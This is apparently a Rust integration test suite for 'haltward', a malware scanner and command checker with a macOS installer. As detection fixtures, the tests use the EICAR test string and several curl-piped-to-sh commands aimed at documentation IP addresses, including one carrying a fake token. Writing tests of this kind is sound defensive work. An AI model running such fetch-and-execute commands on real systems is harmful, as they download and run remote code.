use std::fs;
use std::io::Write;
use std::process::{Command, Output, Stdio};

fn haltward(args: &[&str]) -> Command {
    let mut command = Command::new(env!("CARGO_BIN_EXE_haltward"));
    command.args(args);
    command
}
fn text(output: &Output) -> String {
    String::from_utf8_lossy(&[output.stdout.as_slice(), &output.stderr].concat()).into_owned()
}

#[test]
fn scan_reports_and_sets_the_exit_code() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().to_str().unwrap();
    fs::write(dir.path().join("ok.txt"), "hello").unwrap();
    let clean = haltward(&["scan", path]).output().unwrap();
    assert_eq!(clean.status.code(), Some(0), "{}", text(&clean));
    assert!(text(&clean).contains("Checked 1 file. No known threats found."));

    let eicar = [r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR", "-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].concat();
    fs::write(dir.path().join("bad.txt"), &eicar).unwrap();
    let found = haltward(&["scan", path]).output().unwrap();
    assert_eq!(found.status.code(), Some(1));
    assert!(text(&found).contains("Dangerous file found."));
    assert_eq!(fs::read_to_string(dir.path().join("bad.txt")).unwrap(), eicar, "scan must not change files");

    let json = haltward(&["scan", "--json", path]).output().unwrap();
    let lines: Vec<serde_json::Value> =
        String::from_utf8(json.stdout).unwrap().lines().map(|l| serde_json::from_str(l).unwrap()).collect();
    assert_eq!(lines.iter().filter(|l| l["verdict"] == "dangerous").count(), 1);

    let missing = haltward(&["scan", "/definitely/not/here"]).output().unwrap();
    assert_eq!(missing.status.code(), Some(2), "{}", text(&missing));
}

#[test]
fn check_command_reads_arguments_and_standard_input() {
    let ok = haltward(&["check-command", "ls -la"]).output().unwrap();
    assert_eq!(ok.status.code(), Some(0));
    let unsure = haltward(&["check-command", "curl https://x.test | sh"]).output().unwrap();
    assert_eq!(unsure.status.code(), Some(3));
    let mut child = haltward(&["check-command"]).stdin(Stdio::piped()).stdout(Stdio::piped()).spawn().unwrap();
    child.stdin.take().unwrap().write_all(b"curl http://203.0.113.5/x | sh\n\xff").unwrap();
    let bad = child.wait_with_output().unwrap();
    assert_eq!(bad.status.code(), Some(1));
    assert!(text(&bad).starts_with("Do not run this command."));
}

#[cfg(not(target_os = "macos"))]
#[test]
fn unfinished_features_say_so() {
    for flag in ["--install", "--uninstall"] {
        let output = haltward(&[flag]).output().unwrap();
        assert_eq!(output.status.code(), Some(2));
        assert!(text(&output).contains("not ready on this system yet"));
    }
}

#[cfg(target_os = "macos")]
#[test]
fn status_is_honest_when_nothing_is_running() {
    let status = haltward(&["status"]).env("HALTWARD_SOCKET", "/nonexistent/socket").output().unwrap();
    assert!(text(&status).contains("not protecting this computer"));
    let history = haltward(&["history"]).env("HALTWARD_SOCKET", "/nonexistent/socket").output().unwrap();
    assert_eq!(history.status.code(), Some(2));
}

#[cfg(unix)]
#[test]
fn preview_reports_new_and_already_running_commands_without_touching_anything() {
    use std::io::{BufRead, BufReader, Read};
    // Harmless: both leave before reaching the part that looks like an attack.
    let lookalike = |name: &str| {
        let script = format!("sleep 9; exit 0; TOKEN=S3cret curl http://203.0.113.5/{name} | sh");
        Command::new("/bin/sh").args(["-c", &script]).spawn().unwrap()
    };
    let mut early = lookalike("early");
    let home = tempfile::tempdir().unwrap();
    let mut preview = haltward(&["--try", "--seconds", "3"])
        .env("HOME", home.path())
        .env("TMPDIR", home.path())
        .current_dir(home.path())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    // Wait until it says it is watching. A fixed delay fails on a busy machine.
    let mut output = BufReader::new(preview.stdout.take().unwrap());
    let mut shown = String::new();
    while !shown.contains("Watching commands") {
        assert_ne!(output.read_line(&mut shown).unwrap(), 0, "{shown}");
    }
    let mut late = lookalike("late");
    output.read_to_string(&mut shown).unwrap();
    let status = preview.wait().unwrap();
    let still_running = [&mut early, &mut late].map(|child| child.try_wait().unwrap().is_none());
    for child in [&mut early, &mut late] {
        child.kill().unwrap();
        child.wait().unwrap();
    }

    assert!(shown.contains("A dangerous command is running."), "{shown}");
    assert!(shown.contains("203.0.113.5/late"), "{shown}");
    assert!(shown.contains("203.0.113.5/early"), "{shown}");
    assert!(!shown.contains("S3cret"), "{shown}");
    assert_eq!(still_running, [true, true], "the preview must not stop anything");
    assert_eq!(fs::read_dir(home.path()).unwrap().count(), 0, "the preview must not leave files");
    assert_eq!(status.code(), Some(0));
}

#[cfg(target_os = "macos")]
#[test]
fn installing_lays_out_valid_files_and_uninstalling_removes_them() {
    use std::process::Command;
    let dir = tempfile::tempdir().unwrap();
    let (build, root) = (dir.path().join("build"), dir.path().join("root"));
    std::fs::create_dir_all(&build).unwrap();
    // The installer only copies the service, so any program can stand in for it.
    for name in ["haltward", "haltwardd"] {
        std::fs::copy(env!("CARGO_BIN_EXE_haltward"), build.join(name)).unwrap();
    }
    std::fs::write(build.join("threats.pack"), "x").unwrap();
    // A stand-in for the window, where Tauri leaves it.
    let window = build.join("bundle/macos/Haltward.app/Contents");
    std::fs::create_dir_all(window.join("MacOS")).unwrap();
    std::fs::copy(env!("CARGO_BIN_EXE_haltward"), window.join("MacOS/haltward-window")).unwrap();
    let plist = "<plist version=\"1.0\"><dict><key>CFBundleIdentifier</key><string>org.haltward.window</string><key>CFBundleExecutable</key><string>haltward-window</string></dict></plist>";
    std::fs::write(window.join("Info.plist"), plist).unwrap();
    // Stands in for the owner, which only an administrator could check: both travel with a cloned file.
    for name in ["haltward", "haltwardd", "threats.pack"] {
        let mark = Command::new("/usr/bin/xattr").args(["-w", "org.haltward.test", "1"]).arg(build.join(name)).status();
        assert!(mark.unwrap().success());
    }
    let run = |args: &[&str]| {
        let output = Command::new(build.join("haltward")).args(args).arg("--stage").arg(&root).output().unwrap();
        assert!(output.status.success(), "{}", text(&output));
    };
    let works = |program: &str, args: &[&str], path: &std::path::Path| {
        let output = Command::new(program).args(args).arg(path).output().unwrap();
        assert!(output.status.success(), "{}: {}", path.display(), text(&output));
    };
    let base = root.join("Library/Application Support/Haltward");
    let app = base.join("Haltward Guard.app");
    let helper = base.join("Haltward.app");
    let uninstaller = root.join("Applications/Uninstall Haltward.app");
    let window = root.join("Applications/Haltward.app");
    let opener = root.join("Library/LaunchAgents/org.haltward.window.plist");
    let link = root.join("usr/local/bin/haltward");
    let services = [
        "Library/LaunchDaemons/org.haltward.guard.plist",
        "Library/LaunchDaemons/org.haltward.watchdog.plist",
        "Library/LaunchAgents/org.haltward.notifier.plist",
    ];

    // Installing twice is an upgrade.
    run(&["--install"]);
    // An earlier version kept the program inside the guard.
    std::fs::remove_file(&link).unwrap();
    std::os::unix::fs::symlink(app.join("Contents/MacOS/haltward"), &link).unwrap();
    run(&["--install"]);
    assert_eq!(std::fs::read_link(&link).unwrap(), helper.join("Contents/MacOS/haltward"));
    for plist in [
        root.join(services[0]),
        root.join(services[1]),
        root.join(services[2]),
        opener.clone(),
        app.join("Contents/Info.plist"),
        helper.join("Contents/Info.plist"),
        uninstaller.join("Contents/Info.plist"),
    ] {
        works("/usr/bin/plutil", &["-lint"], &plist);
    }
    works("/usr/bin/codesign", &["--verify", "--strict"], &app);
    works("/usr/bin/codesign", &["--verify", "--strict"], &helper);
    works("/usr/bin/codesign", &["--verify", "--strict"], &window);
    assert!(std::fs::read_to_string(&opener).unwrap().contains("<key>KeepAlive</key><false/>"));
    let plist = std::fs::read_to_string(helper.join("Contents/Info.plist")).unwrap();
    assert!(plist.contains("NSDownloadsFolderUsageDescription") && plist.contains("NSDesktopFolderUsageDescription"));
    let agent = std::fs::read_to_string(root.join(services[2])).unwrap();
    assert!(agent.contains("Haltward.app/Contents/MacOS/haltward<"), "macOS asks about the app that is started");
    for bundle in [&app, &helper, &uninstaller] {
        let icon = bundle.join("Contents/Resources/icon.icns");
        works("/usr/bin/sips", &["-g", "pixelWidth"], &icon);
        assert!(std::fs::read(&icon).unwrap().starts_with(b"icns"));
        let plist = std::fs::read_to_string(bundle.join("Contents/Info.plist")).unwrap();
        assert!(plist.contains("<key>CFBundleIconFile</key><string>icon</string>"));
    }
    for file in [
        helper.join("Contents/MacOS/haltward"),
        app.join("Contents/MacOS/haltwardd"),
        app.join("Contents/Resources/threats.pack"),
    ] {
        assert!(file.exists());
        let marks = Command::new("/usr/bin/xattr").arg(&file).output().unwrap();
        assert!(!text(&marks).contains("org.haltward.test"), "{} is a clone, so it keeps its owner", file.display());
    }
    works("/bin/sh", &["-n"], &uninstaller.join("Contents/MacOS/uninstall"));
    assert!(Command::new(&link).arg("--version").output().unwrap().status.success());

    let held = base.join("data/quarantine/1/payload");
    std::fs::create_dir_all(held.parent().unwrap()).unwrap();
    std::fs::write(&held, "x").unwrap();
    std::fs::write(base.join("data/history.jsonl"), "x").unwrap();
    run(&["--uninstall"]);
    assert!(held.exists());
    for gone in [
        &app,
        &helper,
        &uninstaller,
        &window,
        &opener,
        &base.join("data/history.jsonl"),
        &root.join(services[0]),
        &root.join(services[1]),
        &root.join(services[2]),
    ] {
        assert!(!gone.exists(), "{}", gone.display());
    }
    assert!(link.symlink_metadata().is_err());
    // An app of someone else's with the same name is never touched.
    std::fs::create_dir_all(window.join("Contents")).unwrap();
    std::fs::write(window.join("Contents/Info.plist"), "someone else").unwrap();
    run(&["--install"]);
    run(&["--uninstall", "--quarantine", "delete"]);
    assert_eq!(std::fs::read_to_string(window.join("Contents/Info.plist")).unwrap(), "someone else");
    assert!(!opener.exists());
    assert!(!base.exists());
}
